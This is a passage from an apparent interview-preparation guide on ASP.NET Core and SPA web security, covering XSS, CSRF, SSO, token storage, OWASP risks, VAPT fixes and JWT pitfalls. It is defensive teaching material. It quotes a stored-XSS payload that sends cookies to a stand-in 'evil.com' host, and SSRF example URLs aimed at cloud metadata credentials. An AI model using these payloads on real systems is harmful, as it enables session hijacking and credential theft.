  **A:** Set `options.FallbackPolicy = options.DefaultPolicy;` in `AddAuthorization()`, and opt out login/health endpoints using `[AllowAnonymous]`.

**Common Mistake:**  
Hardcoding complex `if (User.IsInRole(...) && User.HasClaim(...))` checks inside every controller action instead of encapsulating them in a reusable Policy.

---

**Q13. What is Cross-Site Scripting (XSS)? Explain Stored, Reflected, and DOM-based XSS, and how to prevent them.**  
**Difficulty:** Intermediate  
**Priority:** Must Know  

**Interview Answer:**  
**XSS** (Cross-Site Scripting) is an injection attack where an attacker executes malicious JavaScript inside a victim's browser in the context of your trusted site. **Stored XSS** persists the payload in the database; **Reflected XSS** bounces it off an immediate HTTP request/URL; and **DOM-based XSS** occurs purely in client-side JS without touching the server. Defenses include **context-aware output encoding**, **CSP** (Content Security Policy), and `HttpOnly` cookies.

**Detailed Explanation:**  
- **Stored XSS:** Attacker submits `<script>fetch('https://evil.com?c='+document.cookie)</script>` in a feedback/profile form; it is saved in SQL Server and runs for every admin who views that record.
- **Reflected XSS:** Attacker crafts a link `https://portal.com/search?q=<script>...</script>`, and the server reflects `q` unencoded in the HTML response.
- **DOM XSS:** Client JS reads `location.hash` or `searchParams` and writes it directly to `element.innerHTML` or Angular `[innerHTML]` bypassed with `DomSanitizer.bypassSecurityTrustHtml()`.
- **Defenses:**
  1. **Output Encoding:** Razor (`@Model.Name`), Angular (`{{ name }}`), and React (`{name}`) auto-encode by default. Never bypass them unless sanitized with a library like DOMPurify.
  2. **CSP Header:** `Content-Security-Policy: default-src 'self'; script-src 'self'` blocks inline `<script>` tags and unauthorized external scripts.
  3. **`HttpOnly` Cookies:** Prevents JS from reading auth cookies even if XSS occurs.

**Code Example:**
```csharp
// Adding CSP header middleware in ASP.NET Core
app.Use(async (context, next) =>
{
    context.Response.Headers.Append("Content-Security-Policy",
        "default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none';");
    await next();
});
```

**Follow-up Questions:**
- *Q: Does HTML-encoding input before saving it to the database solve XSS?*  
  **A:** No—that's a bad practice because data might be consumed by mobile apps, PDFs, or CSVs. Store raw data (validated) and **encode on output** based on the context (HTML, JS, URL).

**Common Mistake:**  
Using `dangerouslySetInnerHTML` in React or `bypassSecurityTrustHtml()` in Angular on user-supplied strings without running them through a strict HTML sanitizer.

---

**Q14. What is Cross-Site Request Forgery (CSRF) and how do Anti-Forgery Tokens and `SameSite` protect against it?**  
**Difficulty:** Intermediate  
**Priority:** Must Know  

**Interview Answer:**  
**CSRF** (Cross-Site Request Forgery) tricks an authenticated user's browser into sending an unintended state-changing request (like transferring money or changing an email) to your site from a malicious third-party site. Because browsers automatically attach cookies to requests, the server thinks the request is legitimate. You prevent CSRF using **Anti-Forgery Tokens** (Synchronizer Token / Double-Submit Cookie pattern) and **`SameSite=Lax/Strict`** cookies.

**Detailed Explanation:**  
- **How CSRF Works:** You are logged into `bank.com` (session cookie stored). You visit `evil.com`, which has a hidden `<form action="https://bank.com/transfer" method="POST">` that auto-submits. Your browser automatically sends your `bank.com` session cookie!
- **Defenses:**
  1. **Anti-Forgery Tokens (`IAntiforgery`):** The server generates a secret cryptographic token tied to the user's session and sends it in a form field or `XSRF-TOKEN` cookie. The client must read it and send it back in a custom header (`X-XSRF-TOKEN`) or form field. Since `evil.com` cannot read `bank.com`'s cookies/DOM (due to **SOP** — Same-Origin Policy), it cannot forge the token.
  2. **`SameSite=Strict` or `SameSite=Lax`:** Prevents the browser from attaching the auth cookie on cross-site `POST` requests.
  3. **`Authorization: Bearer` Header:** If your API *only* accepts JWTs in the `Authorization` header (never cookies), browsers do not auto-attach it—so CSRF does not apply.

**Code Example:**
```csharp
// ASP.NET Core Anti-Forgery for MVC / Razor / BFF APIs
builder.Services.AddAntiforgery(options =>
{
    options.HeaderName = "X-XSRF-TOKEN"; // Angular HttpClient reads XSRF-TOKEN cookie & sends this header automatically!
});

// Minimal API in .NET 8/9/10 has anti-forgery enabled by default for forms,
// or explicitly via .ValidateAntiforgery() / [ValidateAntiForgeryToken]
```

**Follow-up Questions:**
- *Q: Does CORS prevent CSRF?*  
  **A:** No! CORS only stops `evil.com` from *reading* the response—the browser still *sends* simple `POST` form requests and `GET` requests unless blocked by `SameSite` or anti-forgery tokens.

**Common Mistake:**  
Using `GET` requests for state-changing operations (like `/api/user/delete?id=5`), which bypasses `SameSite=Lax` protection on top-level navigations.

---

## Level 3 – Experienced (2–3 Years)

**Q15. How would you architect Single Sign-On (SSO) with OIDC + PKCE in a .NET + Angular/React Full-Stack Application?**  
**Difficulty:** Experienced (2–3 Years)  
**Priority:** Must Know  

**Interview Answer:**  
In an **OIDC + PKCE SSO** architecture, a central Identity Provider (IdP) authenticates users once and issues tokens for multiple client applications. Each client app redirects unauthenticated users to the IdP using **Authorization Code + PKCE**. Because the user already has an active SSO session cookie at the IdP, subsequent apps log the user in silently without prompting for credentials again.

**Detailed Explanation:**  
- **Architecture Flow:**
  1. **Central IdP** (e.g., Duende IdentityServer, Keycloak, or Microsoft Entra ID) hosts `/authorize`, `/token`, `/.well-known/jwks.json`, and `/endsession`.
  2. **App 1 (e.g., Citizen Portal - Angular):** User clicks Login → redirected to IdP with `code_challenge` → user enters credentials + MFA → IdP sets an SSO session cookie on its own domain and redirects back with `code` → exchanged for ID Token + Access Token.
  3. **App 2 (e.g., PACE / Officer Portal - React/.NET):** User navigates to App 2 → redirected to the same IdP → IdP sees its valid SSO cookie → immediately redirects back with `code` (seamless SSO, no password prompt).
  4. **Backend (.NET 9/10 Web APIs):** Configured with `AddJwtBearer()`, validating `Authority`, `Audience`, signature via JWKS, and RBAC/Policy claims.
  5. **Single Logout (SLO):** Calling the IdP's `end_session_endpoint` clears the IdP SSO cookie and notifies/redirects client apps to clear their local state.

**Practical Example:**  
In my work on PACE and public-sector portals `[Fill in: specific IdP used, e.g., Keycloak / custom IdentityServer, and number of integrated apps]`, implementing OIDC with PKCE eliminated separate login silos across portals while enforcing centralized RBAC claims and token validation across .NET Web APIs.

**Code Example:**
```csharp
// .NET Web API validating tokens from central OIDC IdP
builder.Services.AddAuthentication(JwtBearerDefaults.AuthenticationScheme)
    .AddJwtBearer(options =>
    {
        options.Authority = builder.Configuration["Oidc:Authority"]; // e.g. https://sso.mponline.gov.in
        options.Audience = "pace-backend-api";
        options.MapInboundClaims = false; // Keep standard OIDC claim names ("sub", "role")
    });
```

**Follow-up Questions:**
- *Q: How do you handle silent token renewal in an SPA if third-party cookies are blocked?*  
  **A:** Modern browsers block third-party cookies in hidden iframes (`prompt=none`). The modern solution is either **Refresh Token Rotation** (with short-lived refresh tokens) or the **BFF (Backend-for-Frontend)** pattern.

**Common Mistake:**  
Sharing the same database/credentials across apps and calling it "SSO," or forgetting `end_session_endpoint` on logout so the user is instantly logged back in on the next redirect.

---

**Q16. Compare Token Storage strategies in SPAs: `localStorage` vs `sessionStorage` vs `HttpOnly` Cookie via BFF.**  
**Difficulty:** Experienced (2–3 Years)  
**Priority:** Must Know  

**Interview Answer:**  
Storing JWTs in **`localStorage`** or **`sessionStorage`** exposes them to **XSS** attacks because any JavaScript running on the page (including compromised npm packages) can read them. The industry-recommended best practice is the **BFF (Backend-for-Frontend)** pattern, where a lightweight ASP.NET Core proxy handles the OIDC flow, stores tokens securely on the server/encrypted `HttpOnly; Secure; SameSite=Lax` cookie, and attaches the Access Token when forwarding API calls.

**Detailed Explanation:**  
- **`localStorage`:** Persists across tabs and browser restarts. High XSS risk—one XSS vulnerability compromises all tokens permanently until expiry.
- **`sessionStorage`:** Cleared when the tab closes, slightly smaller attack window, but **still fully readable by JS (vulnerable to XSS)** and breaks multi-tab SSO UX.
- **In-Memory (JS variable / Angular Signal / React State):** Cannot be read from storage, but lost on page refresh (F5), requiring silent auth or a refresh token.
- **`HttpOnly` Cookie via BFF (Gold Standard):** The Angular/React SPA never sees the Access or Refresh Token. The BFF (built with ASP.NET Core + **YARP** — Yet Another Reverse Proxy) keeps tokens server-side and issues an encrypted `HttpOnly`, `Secure`, `SameSite=Lax` session cookie + CSRF header.

| Storage Mechanism | Survives Page Refresh? | Vulnerable to XSS? | Vulnerable to CSRF? | Verdict |
| :--- | :--- | :--- | :--- | :--- |
| **`localStorage`** | Yes (across tabs) | **Yes (High Risk)** | No | Avoid for sensitive tokens |
| **`sessionStorage`** | Yes (same tab only) | **Yes (High Risk)** | No | Avoid for sensitive tokens |
| **In-Memory (JS)** | No (lost on F5) | Harder, but still accessible via JS hooks | No | Good if paired with BFF/cookie refresh |
| **`HttpOnly` Cookie (BFF)** | **Yes** | **No** (JS cannot read cookie) | Yes (mitigated by `SameSite` + Anti-forgery) | **Recommended Best Practice** |

**Practical Example:**  
In high-security financial or public-sector portals undergoing strict VAPT, storing JWTs in `localStorage` is frequently flagged as a Medium/High finding ("Sensitive Token Stored in Web Storage"). Moving to a BFF or `HttpOnly` cookie architecture resolves this finding completely.

**Follow-up Questions:**
- *Q: If you can't refactor an existing SPA to a BFF immediately, how do you reduce risk?*  
  **A:** Keep Access Tokens in memory only, use short expiry (5 mins), enforce a strict CSP to block XSS, and store the Refresh Token in an `HttpOnly; Secure; SameSite=Strict` cookie scoped to `/auth/refresh`.

**Common Mistake:**  
Assuming `sessionStorage` is "safe from XSS." Both `localStorage` and `sessionStorage` are equally accessible to `window` JavaScript.

---

**Q17. Walk through key OWASP Top 10 vulnerabilities and how you mitigate them in .NET Full-Stack apps.**  
**Difficulty:** Experienced (2–3 Years)  
**Priority:** Must Know  

**Interview Answer:**  
The **OWASP Top 10** lists the most critical web application security risks. Key items for .NET developers include **A01: Broken Access Control** (e.g., IDOR), **A02: Cryptographic Failures**, **A03: Injection** (SQLi/XSS), **A05: Security Misconfiguration**, and **A10: SSRF** (Server-Side Request Forgery). Mitigation requires defense-in-depth: server-side resource authorization, parameterized queries, TLS + strong hashing, hardened headers, and URL allowlisting.

**Detailed Explanation:**  
- **A01 – Broken Access Control (e.g., IDOR — Insecure Direct Object Reference):** User changes `/api/applications/105` to `106` and views someone else's data. *Fix:* Always verify ownership (`entity.UserId == currentUserId`) on the server; use non-sequential GUIDs where appropriate.
- **A02 – Cryptographic Failures:** Weak TLS, storing plain-text PII, or using MD5/SHA1. *Fix:* Enforce HTTPS/HSTS, use `PasswordHasher` / Argon2id, and ASP.NET Core **Data Protection API** or AES-256-GCM.
- **A03 – Injection:** SQLi, Command Injection, XSS. *Fix:* EF Core LINQ / `SqlParameter`, output encoding, CSP.
- **A05 – Security Misconfiguration:** Stack traces in production, default credentials, permissive CORS (`AllowAnyOrigin()`), missing security headers. *Fix:* `UseExceptionHandler`, strict CORS, security headers middleware.
- **A07 – Identification & Authentication Failures:** Weak passwords, no rate limiting on `/login`, missing token validation. *Fix:* ASP.NET Core Rate Limiting (`AddRateLimiter`), MFA, account lockout.
- **A10 – SSRF:** Server fetches an attacker-supplied URL (e.g., `http://169.254.169.254/latest/meta-data/`). *Fix:* Validate and allowlist domains/IPs, block private/loopback IP ranges.

**Practical Example:**  
In public-sector portals, **IDOR** is one of the most common business-logic flaws—for instance, downloading another citizen's PDF receipt by incrementing `?receiptId=1001`. Every `[HttpGet("{id}")]` endpoint must filter by `UserId` from `HttpContext.User`, never trust `userId` sent in the request body/query.

**Code Example:**
```csharp
// Preventing IDOR in EF Core
var userId = User.FindFirstValue(ClaimTypes.NameIdentifier);
var application = await _db.Applications
    .FirstOrDefaultAsync(a => a.Id == id && a.ApplicantUserId == userId);

if (application == null) return NotFound(); // Do not leak whether the ID exists for another user
```

**Follow-up Questions:**
- *Q: Why return `404 Not Found` (or `403`) instead of `400` when an IDOR check fails?*  
  **A:** Returning `404` when filtering by `Id && UserId` prevents attackers from enumerating valid IDs belonging to other users.

**Common Mistake:**  
Hiding a button or route in Angular/React (`*ngIf="isAdmin"`) and thinking the feature is secured—client-side checks are UX only; attackers call the API directly with Postman/curl.

---

**Q18. What are the most common VAPT findings in .NET / Web Applications and how do you fix them?**  
**Difficulty:** Experienced (2–3 Years)  
**Priority:** Must Know  

**Interview Answer:**  
In **VAPT** (Vulnerability Assessment and Penetration Testing) audits for .NET web apps, the most frequent findings are: **missing security headers** (`X-Frame-Options`, `X-Content-Type-Options`, `CSP`, `HSTS`), **verbose error stack traces / server version headers** (`Server: Kestrel`, `X-Powered-By`), **insecure cookies** (missing `HttpOnly`/`Secure`/`SameSite`), **overly permissive CORS**, **missing rate limiting**, and **IDOR**.

**Detailed Explanation & Remediation:**  
1. **Missing Security Headers:** Add `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY` (or CSP `frame-ancestors 'none'` against Clickjacking), `Referrer-Policy: strict-origin-when-cross-origin`, and `Content-Security-Policy`.
2. **Server Fingerprinting (`Server: Kestrel` / `X-Powered-By: ASP.NET`):** Configure `options.AddServerHeader = false;` in Kestrel (`Program.cs`) and remove `X-Powered-By` in IIS `web.config`.
3. **Verbose Stack Traces:** Never use `UseDeveloperExceptionPage()` in Production. Use `app.UseExceptionHandler("/error")` (or `IExceptionHandler` in .NET 8/9/10) returning standardized `ProblemDetails` without internal details.
4. **Weak CORS:** Never combine `AllowAnyOrigin()` with `AllowCredentials()` (ASP.NET Core blocks it, and `SetIsOriginAllowed(_ => true)` is a dangerous bypass!). Explicitly list allowed origins from `appsettings.json`.
5. **Insecure Cookies & Missing Rate Limiting:** Enforce `CookieSecurePolicy.Always` and `AddRateLimiter()` on login/OTP endpoints to stop brute-force attacks.

**Practical Example:**  
While preparing PACE and public-sector portals for CERT-In / third-party VAPT clearance `[Fill in: any specific VAPT tool or audit cycle if applicable]`, I remediated header disclosure, tightened CORS policies, enforced `HttpOnly`/`Secure` cookies, and added server-side ownership checks and rate limiting on OTP/login endpoints.

**Code Example:**
```csharp
// Program.cs: Hardening Kestrel, CORS, and Security Headers
builder.WebHost.ConfigureKestrel(o => o.AddServerHeader = false);

builder.Services.AddCors(o => o.AddPolicy("StrictCors", p =>
    p.WithOrigins("https://portal.example.gov.in")
     .WithMethods("GET", "POST", "PUT", "DELETE")
     .WithHeaders("Authorization", "Content-Type", "X-XSRF-TOKEN")
     .AllowCredentials()));

app.Use(async (ctx, next) =>
{
    ctx.Response.Headers.Append("X-Content-Type-Options", "nosniff");
    ctx.Response.Headers.Append("X-Frame-Options", "DENY");
    ctx.Response.Headers.Append("Referrer-Policy", "strict-origin-when-cross-origin");
    await next();
});
```

**Follow-up Questions:**
- *Q: In legacy ASP.NET (.NET Framework), how were stack traces hidden vs modern .NET 9/10?*  
  **A:** Legacy apps used `<customErrors mode="On" />` in `web.config`. Modern .NET uses `app.UseExceptionHandler()` or `IExceptionHandler` returning RFC 7807 `ProblemDetails`.

**Common Mistake:**  
Using `SetIsOriginAllowed(origin => true)` as a quick fix for CORS errors in development and accidentally shipping it to production.

---

**Q19. How do you implement Resource-Based Authorization in ASP.NET Core using `IAuthorizationHandler`?**  
**Difficulty:** Experienced (2–3 Years)  
**Priority:** Frequently Asked  

**Interview Answer:**  
Standard `[Authorize(Policy = "...")]` runs *before* your controller action executes, so it cannot inspect a database entity like an `Order` or `Application`. **Resource-Based Authorization** solves this by passing the loaded entity into `IAuthorizationService.AuthorizeAsync(User, resource, policyName)` inside the action, which invokes a custom `AuthorizationHandler<TRequirement, TResource>` to enforce ownership or business rules.

**Detailed Explanation:**  
1. Define an `IAuthorizationRequirement` (e.g., `DocumentOwnerRequirement`).
2. Create a handler inheriting `AuthorizationHandler<DocumentOwnerRequirement, Document>` and override `HandleRequirementAsync`.
3. Register the handler as a singleton/scoped service (`AddScoped<IAuthorizationHandler, DocumentOwnerHandler>()`) and add the policy in `AddAuthorization()`.
4. Call `await _authService.AuthorizeAsync(User, doc, "DocumentOwnerPolicy")` after fetching `doc` from EF Core.

**Code Example:**
```csharp
public class DocumentOwnerRequirement : IAuthorizationRequirement { }

public class DocumentOwnerHandler : AuthorizationHandler<DocumentOwnerRequirement, Document>
{
    protected override Task HandleRequirementAsync(
        AuthorizationHandlerContext context,
        DocumentOwnerRequirement requirement,
        Document resource)
    {
        var userId = context.User.FindFirstValue(ClaimTypes.NameIdentifier);
        if (resource.OwnerId == userId || context.User.IsInRole("Admin"))
        {
            context.Succeed(requirement);
        }
        return Task.CompletedTask;
    }
}

// In Controller:
var authResult = await _authorizationService.AuthorizeAsync(User, doc, "DocumentOwnerPolicy");
if (!authResult.Succeeded) return Forbid();
```

**Follow-up Questions:**
- *Q: If your handler has multiple requirements and you don't call `context.Succeed()`, what happens?*  
  **A:** Authorization fails unless another handler for that requirement succeeds. Calling `context.Fail()` explicitly fails the entire authorization even if other handlers succeeded.

**Common Mistake:**  
Registering an `IAuthorizationHandler` that injects a `DbContext` (Scoped) as a `Singleton`, causing a captive dependency runtime exception. Use `AddScoped` if it uses `DbContext`.

---

**Q20. How does ASP.NET Core handle Password Hashing, Secret Management, and Data Protection compared to legacy .NET Framework?**  
**Difficulty:** Experienced (2–3 Years)  
**Priority:** Frequently Asked  

**Interview Answer:**  
Modern .NET 9/10 uses `PasswordHasher<TUser>` (**PBKDF2** with HMAC-SHA256/512, random salt, and high iteration counts), **Data Protection API** (`IDataProtector`) for encrypting cookies/tokens with automatic key rotation, and **User Secrets / Environment Variables / Azure Key Vault** for secrets. Legacy .NET Framework relied on static `<machineKey>` in `web.config`, `FormsAuthentication`, and older Membership providers (some of which used weak SHA1).

**Detailed Explanation:**  
- **Password Hashing:** `PasswordHasher<T>` embeds a version byte (`0x01` for Identity V3), salt, and iteration count inside the hash string, allowing seamless upgrades without breaking existing logins (`SuccessRehashNeeded`). For even stronger GPU/ASIC resistance, **Argon2id** (`Konscious.Security.Cryptography.Argon2`) is recommended for new systems.
- **Data Protection API:** Replaces legacy `MachineKey`. In a load-balanced web farm (IIS/Kubernetes), you must persist Data Protection keys to a shared store (Redis, SQL Server, or Azure Blob Storage) and protect them at rest (DPAPI/Certificate/Key Vault), otherwise auth cookies and anti-forgery tokens fail when requests hit different servers.
- **Secret Management:** Never commit connection strings or JWT signing keys to `appsettings.json` in Git. Use `dotnet user-secrets` locally and Environment Variables / Key Vault in production.

**Code Example:**
```csharp
// Sharing Data Protection keys across multiple instances (Redis / EF Core)
builder.Services.AddDataProtection()
    .SetApplicationName("PACE-Portal")
    .PersistKeysToDbContext<AppDbContext>(); // Requires Microsoft.AspNetCore.DataProtection.EntityFrameworkCore
```

**Follow-up Questions:**
- *Q: What happens if you deploy a .NET Web API with Cookie/Anti-forgery auth to 2 load-balanced servers without `PersistKeysTo...`?*  
  **A:** Server B cannot decrypt cookies or anti-forgery tokens created by Server A, causing random `401`s and `400 Bad Request` anti-forgery errors.

**Common Mistake:**  
Hardcoding secrets in `appsettings.Production.json` inside source control.

---

**Q21. What are the key best practices for securing ASP.NET Core Web APIs (Rate Limiting, CORS, Input Validation, JWT)?**  
**Difficulty:** Experienced (2–3 Years)  
**Priority:** Frequently Asked  

**Interview Answer:**  
Securing an ASP.NET Core Web API requires layered defenses: **Rate Limiting** (`AddRateLimiter`) to stop brute-force and DDoS; strict **CORS** allowlisting; **Input Validation** (Data Annotations / FluentValidation) with strict DTOs to prevent **Over-Posting (Mass Assignment)**; **HTTPS/HSTS**; and strict **JWT Bearer** validation (`Issuer`, `Audience`, `Lifetime`, `ClockSkew`).

**Detailed Explanation:**  
- **Over-Posting / Mass Assignment:** Never bind an EF Core entity directly to a `[HttpPost]` controller parameter! An attacker could send `"isAdmin": true` in the JSON body. Always use dedicated **DTOs** (Data Transfer Objects) or `record`s.
- **Built-in Rate Limiting (.NET 7–10):** Protects `/login`, `/send-otp`, and `/forgot-password` from credential stuffing and OTP bombing using Fixed Window, Sliding Window, or Token Bucket limiters.
- **Request Size Limits:** Prevent large-payload DoS attacks using `[RequestSizeLimit(1_048_576)]` on file upload endpoints and validating file magic bytes (not just `.FileName` extension).

**Code Example:**
```csharp
// Built-in Rate Limiting for OTP / Login endpoints (.NET 9/10)
builder.Services.AddRateLimiter(options =>
{
    options.RejectionStatusCode = StatusCodes.Status429TooManyRequests;
    options.AddFixedWindowLimiter("OtpPolicy", opt =>
    {
        opt.Window = TimeSpan.FromMinutes(1);
        opt.PermitLimit = 3; // Max 3 OTP requests per minute
    });
});

app.UseRateLimiter();

// Minimal API / Controller
[EnableRateLimiting("OtpPolicy")]
[HttpPost("send-otp")]
public IActionResult SendOtp([FromBody] OtpRequestDto dto) => Ok();
```

**Follow-up Questions:**
- *Q: Why is validating only the file extension (`.pdf`, `.jpg`) on upload endpoints insufficient?*  
  **A:** Attackers can rename `malware.exe` or `shell.aspx` to `photo.jpg`. Always inspect the **magic bytes** (file signature), generate a random GUID filename, and store uploads outside `wwwroot`.

**Common Mistake:**  
Accepting EF Core entities directly as `[FromBody]` parameters, exposing internal columns like `Role`, `Balance`, or `IsVerified` to Mass Assignment attacks.

---

**Q22. Explain Server-Side Request Forgery (SSRF) and Open Redirect vulnerabilities in .NET.**  
**Difficulty:** Experienced (2–3 Years)  
**Priority:** Good to Know  

**Interview Answer:**  
**SSRF** (Server-Side Request Forgery) happens when a backend fetches a user-supplied URL, allowing an attacker to probe internal services (`http://localhost:5000/admin`) or cloud metadata endpoints (`http://169.254.169.254`). **Open Redirect** happens when a login/logout endpoint redirects to an unvalidated `returnUrl`, enabling phishing attacks. Prevent SSRF by allowlisting domains and blocking private IPs, and prevent Open Redirects using `Url.IsLocalUrl(returnUrl)`.

**Detailed Explanation:**  
- **SSRF Example:** A "Fetch Profile Picture from URL" or "Webhook" feature takes `imageUrl` and calls `await httpClient.GetAsync(imageUrl)`. An attacker passes `http://169.254.169.254/latest/meta-data/iam/security-credentials/` to steal AWS/Azure credentials.
- **Open Redirect Example:** `https://portal.gov.in/login?returnUrl=https://evil-phishing.com`. After the user logs in on the trusted site, they are redirected to a fake clone.

**Code Example:**
```csharp
// 1. Preventing Open Redirect in ASP.NET Core
if (!string.IsNullOrEmpty(returnUrl) && Url.IsLocalUrl(returnUrl))
    return LocalRedirect(returnUrl);
return RedirectToAction("Index", "Home");

// 2. Basic SSRF mitigation: Allowlist scheme & host + block private IPs
if (!Uri.TryCreate(inputUrl, UriKind.Absolute, out var uri) ||
    uri.Scheme != Uri.UriSchemeHttps ||
    !allowedHosts.Contains(uri.Host))
{
    return BadRequest("Invalid or disallowed URL.");
}
```

**Follow-up Questions:**
- *Q: Is checking `uri.Host != "localhost"` enough to stop SSRF?*  
  **A:** No! Attackers can use `127.0.0.1`, `[::1]`, `0.0.0.0`, decimal IP `2130706433`, or DNS records resolving to `10.0.0.1`. Resolve the DNS IP first and block all RFC 1918 / loopback / link-local IP ranges.

**Common Mistake:**  
Using `Redirect(returnUrl)` instead of `LocalRedirect(returnUrl)` in login/SSO callbacks.

---

## Level 4 – Tricky & Follow-up Questions

**Q23. "JWTs are encrypted, right?" — Explain JWS vs JWE, and common JWT validation traps (`alg: none`, `Audience`, `kid`).**  
**Difficulty:** Tricky / Follow-up  
**Priority:** Must Know  

**Interview Answer:**  
**No**, standard JWTs are **JWS** (JSON Web Signature)—they are **signed**, not encrypted. The Header and Payload are only **Base64Url-encoded**, meaning anyone who intercepts the token can read every claim inside it. If confidentiality of the payload is required, you must use **JWE** (JSON Web Encryption). Common JWT traps include accepting `alg: none`, skipping `aud`/`iss` validation, and `kid` path traversal.

**Detailed Explanation:**  
- **JWS (3 parts: `Header.Payload.Signature`):** Guarantees **integrity** (cannot be tampered with), **not confidentiality**. Never put passwords, Aadhaar, or sensitive PII in a JWS.
- **JWE (5 parts: `Header.EncryptedKey.IV.Ciphertext.Tag`):** Encrypts the payload so only the holder of the decryption key can read it.
- **Classic JWT Traps:**
  1. **`alg: none` Attack:** Older JWT libraries trusted the `alg` header in the incoming token. An attacker changed `"alg": "RS256"` to `"alg": "none"` and stripped the signature. (Modern ASP.NET Core `JsonWebTokenHandler` rejects `none` by default unless `RequireSignedTokens = false`).
  2. **Missing `Audience` (`aud`) Check:** Setting `ValidateAudience = false` lets a token issued for App A be replayed against App B.
  3. **Symmetric/Asymmetric Confusion:** Tricking a naive verifier into using the RSA *public key* as an HS256 *HMAC secret*.

**Follow-up Questions:**
- *Q: If you inspect a JWT on `jwt.io`, are you breaking its security?*  
  **A:** No, `jwt.io` simply Base64Url-decodes the header and payload—which is public by design. However, never paste production secrets or live production tokens into third-party websites.

**Common Mistake:**  
Assuming JWTs hide data from the client or network sniffers, and putting sensitive user data inside JWT claims.

---

**Q24. If JWTs are stateless, how do you immediately log out a user or revoke access when an account is deactivated or roles change?**  
**Difficulty:** Tricky / Follow-up  
**Priority:** Must Know  

**Interview Answer:**  
A pure stateless JWT cannot be revoked until it expires. In production, you solve this using **short-lived Access Tokens** (e.g., 5 minutes) paired with **revokable Refresh Tokens**, or by introducing a **distributed token blocklist / security stamp** in Redis checked by middleware on sensitive endpoints.

**Detailed Explanation:**  
1. **Short-Lived Access Tokens (5–10 mins) + Refresh Token Revocation:** Most practical approach. When an admin deactivates a user, revoke their Refresh Token in the DB; they lose access within minutes.
2. **Redis Blocklist (Immediate Revocation):** On logout or deactivation, store the token's `jti` (or `UserId` + `RevokedAt` timestamp) in Redis with a TTL equal to the remaining Access Token lifetime. A lightweight middleware or `OnTokenValidated` event checks Redis.
3. **Security Stamp (ASP.NET Core Identity):** Store a `SecurityStamp` GUID in the user's DB record and inside the token. When roles or password change, rotate the `SecurityStamp` in the DB and validate it periodically or on critical actions.

**Code Example:**
```csharp
// Checking a Redis revocation list inside JwtBearerEvents
options.Events = new JwtBearerEvents
{
    OnTokenValidated = async context =>
    {
        var jti = context.Principal?.FindFirstValue(JwtRegisteredClaimNames.Jti);
        var cache = context.HttpContext.RequestServices.GetRequiredService<IDistributedCache>();
        if (jti != null && await cache.GetStringAsync($"revoked:{jti}") != null)
        {
            context.Fail("Token has been revoked.");
        }
    }
};
```

**Follow-up Questions:**
- *Q: Doesn't checking Redis on every request defeat the "stateless" benefit of JWT?*  
  **A:** Partially, yes—it adds a ~1ms Redis lookup, which is why many systems compromise by using 5-minute Access Tokens without a blocklist, reserving Redis checks only for high-security actions (e.g., password change, payments).

**Common Mistake:**  
Deleting the JWT from `localStorage` on the frontend during "Logout" and assuming the token is invalidated on the server. If someone copied that JWT beforehand, it still works until `exp`.

---

**Q25. Why doesn't `SameSite=Lax` protect *all* state-changing requests, and do you still need CSRF protection when using JWTs?**  
**Difficulty:** Tricky / Follow-up  
**Priority:** Frequently Asked  

**Interview Answer:**  
`SameSite=Lax` *does* send cookies on top-level `GET` navigations (clicking a link or `window.location`), so if any `GET` endpoint modifies state (bad practice), `SameSite=Lax` won't stop CSRF. Furthermore, `SameSite` treats subdomains (`sub.example.com` and `app.example.com`) as **same-site**, so a compromised subdomain can still launch CSRF. Regarding JWTs: you **don't** need CSRF protection if JWTs are sent in the `Authorization: Bearer` header, **but you DO need CSRF protection if you store the JWT inside a cookie**.

**Detailed Explanation:**  
- **Same-Site vs Same-Origin:** `a.example.com` and `b.example.com` are **different origins** (CORS/SOP applies), but they are **same-site**! So `SameSite=Strict/Lax` still sends cookies between subdomains.
- **2-Minute Lax+POST Quirk:** Historically, Chrome had a 2-minute window for cookies without an explicit `SameSite` attribute where cross-site POSTs were allowed. Always set `SameSite` explicitly.
- **JWT + Cookie = CSRF Risk:** Many teams move JWTs into `HttpOnly` cookies to stop XSS, forgetting that cookies are auto-sent by browsers—reintroducing CSRF unless paired with `SameSite` and an Anti-Forgery header (`X-XSRF-TOKEN`).

**Follow-up Questions:**
- *Q: What is the difference between "Same-Origin" and "Same-Site"?*  
  **A:** **Same-Origin** requires matching Scheme + Host + Port (`https://a.site.com:443`). **Same-Site** only checks the registrable domain (`site.com`).

**Common Mistake:**  
Thinking "we use JWT, so we are immune to CSRF" even though the JWT is stored in a cookie.

---

**Q26. Why does `401` vs `403` behave differently between Cookie Auth and JWT Bearer Auth, and why did .NET 8/9/10 introduce `MapInboundClaims = false`?**  
**Difficulty:** Tricky / Follow-up  
**Priority:** Frequently Asked  

**Interview Answer:**  
By default, **Cookie Authentication** redirects `401` challenges to `/Account/Login` (`302 Redirect`) and `403` to `/Account/AccessDenied`, which breaks SPAs/APIs expecting JSON `401`/`403` status codes. **JWT Bearer** returns `401`/`403` directly. Also, legacy ASP.NET Core mapped short OIDC claims (`sub`, `role`) into verbose XML URIs (`http://schemas.xmlsoap.org/...`). Modern .NET 8/9/10 uses `JsonWebTokenHandler` and `MapInboundClaims = false` to preserve clean standard claim names.

**Detailed Explanation:**  
- **Cookie Auth in APIs:** If you use Cookie Auth (e.g., ASP.NET Core Identity cookies or BFF) for an Angular/React SPA, an unauthenticated `fetch('/api/data')` will receive a `302` redirect to HTML `/Account/Login` instead of `401`! Fix it by overriding `OnRedirectToLogin` and `OnRedirectToAccessDenied` to return `401` and `403` for `/api` requests.
- **Claim Mapping Trap:** Historically, `JwtSecurityTokenHandler` translated `"sub"` → `ClaimTypes.NameIdentifier` (`http://schemas.xmlsoap.org/ws/2005/05/identity/claims/nameidentifier`). Setting `options.MapInboundClaims = false;` keeps `"sub"` as `"sub"` and `"role"` as `"role"` (make sure `TokenValidationParameters.RoleClaimType = "role"` and `NameClaimType = "sub"` match!).

**Code Example:**
```csharp
builder.Services.ConfigureApplicationCookie(options =>
{
    options.Events.OnRedirectToLogin = ctx =>
    {
        if (ctx.Request.Path.StartsWithSegments("/api"))
        {
            ctx.Response.StatusCode = StatusCodes.Status401Unauthorized;
            return Task.CompletedTask;
        }
        ctx.Response.Redirect(ctx.RedirectUri);
        return Task.CompletedTask;
    };
});
```

**Follow-up Questions:**
- *Q: What replaced `JwtSecurityTokenHandler` in .NET 8/9/10?*  
  **A:** `Microsoft.IdentityModel.JsonWebTokens.JsonWebTokenHandler`, which is ~20-30% faster, allocates less memory, and is the default in `JwtBearerHandler`.

**Common Mistake:**  
